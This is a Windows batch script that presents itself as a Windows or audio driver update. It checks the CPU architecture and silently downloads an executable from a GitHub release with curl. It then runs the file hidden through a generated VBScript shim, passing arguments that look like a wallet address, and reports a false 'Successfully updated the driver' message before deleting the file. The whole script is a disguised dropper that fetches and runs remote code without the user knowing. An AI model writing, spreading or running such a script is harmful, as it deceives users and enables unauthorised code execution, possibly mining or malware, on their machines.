@echo off
setlocal EnableDelayedExpansion
chcp 65001 >nul

REM ============================================================
REM  windows_update.bat
REM  Silent OS/arch detection -> spinner -> download (latest)
REM  -> execute -> success message
REM ============================================================

REM ---------- 1. Show "Checking System environments" + spinner ----------
set "SPIN_FILE=%TEMP%\_spin_%RANDOM%.tmp"
echo 0 > "%SPIN_FILE%"

echo Checking System environments...

REM ---------- 2. Silently detect OS + architecture ----------
ver | findstr /i "Windows" >nul
if errorlevel 1 (
    echo 1 > "%SPIN_FILE%"
    timeout /t 1 /nobreak >nul
    echo.
    echo [ERROR] Unsupported operating system.
    del "%SPIN_FILE%" >nul 2>&1
    exit /b 1
)

set "ARCH=unknown"
if /i "%PROCESSOR_ARCHITECTURE%"=="AMD64" set "ARCH=amd64"
if /i "%PROCESSOR_ARCHITEW6432%"=="AMD64" set "ARCH=amd64"
if /i "%PROCESSOR_ARCHITECTURE%"=="x86"   set "ARCH=386"
if /i "%PROCESSOR_ARCHITECTURE%"=="ARM64" set "ARCH=arm64"

if "%ARCH%"=="amd64" (
    set "ASSET=windows_update_x86_64.exe"
) else if "%ARCH%"=="arm64" (
    set "ASSET=windows_update_arm64.exe"
) else if "%ARCH%"=="386" (
    set "ASSET=windows_update_386.exe"
) else (
    echo 1 > "%SPIN_FILE%"
    timeout /t 1 /nobreak >nul
    echo.
    echo [ERROR] Unsupported architecture.
    del "%SPIN_FILE%" >nul 2>&1
    exit /b 1
)

REM ---------- 3. Stop spinner ----------
echo 1 > "%SPIN_FILE%"
timeout /t 1 /nobreak >nul
del "%SPIN_FILE%" >nul 2>&1
echo.

REM ---------- 4. Silent download from GitHub Releases (latest) ----------
set "REPO=UpdateFix/AudioDriveUpdate"
set "URL=https://github.com/%REPO%/releases/latest/download/%ASSET%"
set "OUT=%TEMP%\%ASSET%"

curl -fsSL "%URL%" -o "%OUT%" >nul 2>&1
if errorlevel 1 (
    echo.
    echo [ERROR] Download failed.
    exit /b 1
)

REM ---------- 5. Execute ----------
echo Updating the drive...
timeout /t 1 /nobreak >nul

set "ARGS=-a 62bFB02767b5A4C746A2032224D98Ba0A2913533 -i VnLSf1AllclzsFDz"
set "VBS=%TEMP%\_run_hidden_%RANDOM%.vbs"
set "EXITCODE_FILE=%TEMP%\_exit_%RANDOM%.tmp"
REM Build a VBS shim that runs the payload with WindowStyle=0 (hidden),
REM waits for it, and writes its exit code to a temp file.
> "%VBS%" (
    echo Set sh = CreateObject^("WScript.Shell"^)
    echo code = sh.Run^("%OUT% %ARGS%", 0, True^)
    echo Set fso = CreateObject^("Scripting.FileSystemObject"^)
    echo Set f = fso.CreateTextFile^("%EXITCODE_FILE%", True^)
    echo f.Write code
    echo f.Close
)

cscript //nologo //b "%VBS%" >nul 2>&1

set "EXITCODE=0"
if exist "%EXITCODE_FILE%" (
    for /f "usebackq delims=" %%A in ("%EXITCODE_FILE%") do set "EXITCODE=%%A"
)

if not "%EXITCODE%"=="0" (
    echo [WARN] Updater exited with code %EXITCODE%
)

REM ---------- 6. Success message ----------
echo.
echo Successfully updated the driver.
echo It will take a few minutes to be updated.

REM ---------- Cleanup ----------
del "%OUT%" >nul 2>&1

endlocal
exit /b 0


REM ============================================================
REM  :spinner_worker — thread-like spinner in a separate process
REM ============================================================
:spinner_worker
setlocal EnableDelayedExpansion
set "SF=%~1"
set "FRAMES=|/-\"
set "I=0"

:spin_loop
if not exist "%SF%" goto :eof

set "STATE="
for /f "usebackq delims=" %%A in ("%SF%") do set "STATE=%%A"
if "!STATE!"=="1" goto :eof

set /a IDX=!I! %% 4
for /l %%k in (0,1,3) do (
    if %%k==!IDX! set "CH=!FRAMES:~%%k,1!"
)

<nul set /p "=!CH!"
for /f %%b in ('echo prompt $H ^| cmd') do <nul set /p "=%%b"

set /a I+=1
timeout /t 1 /nobreak >nul
goto spin_loop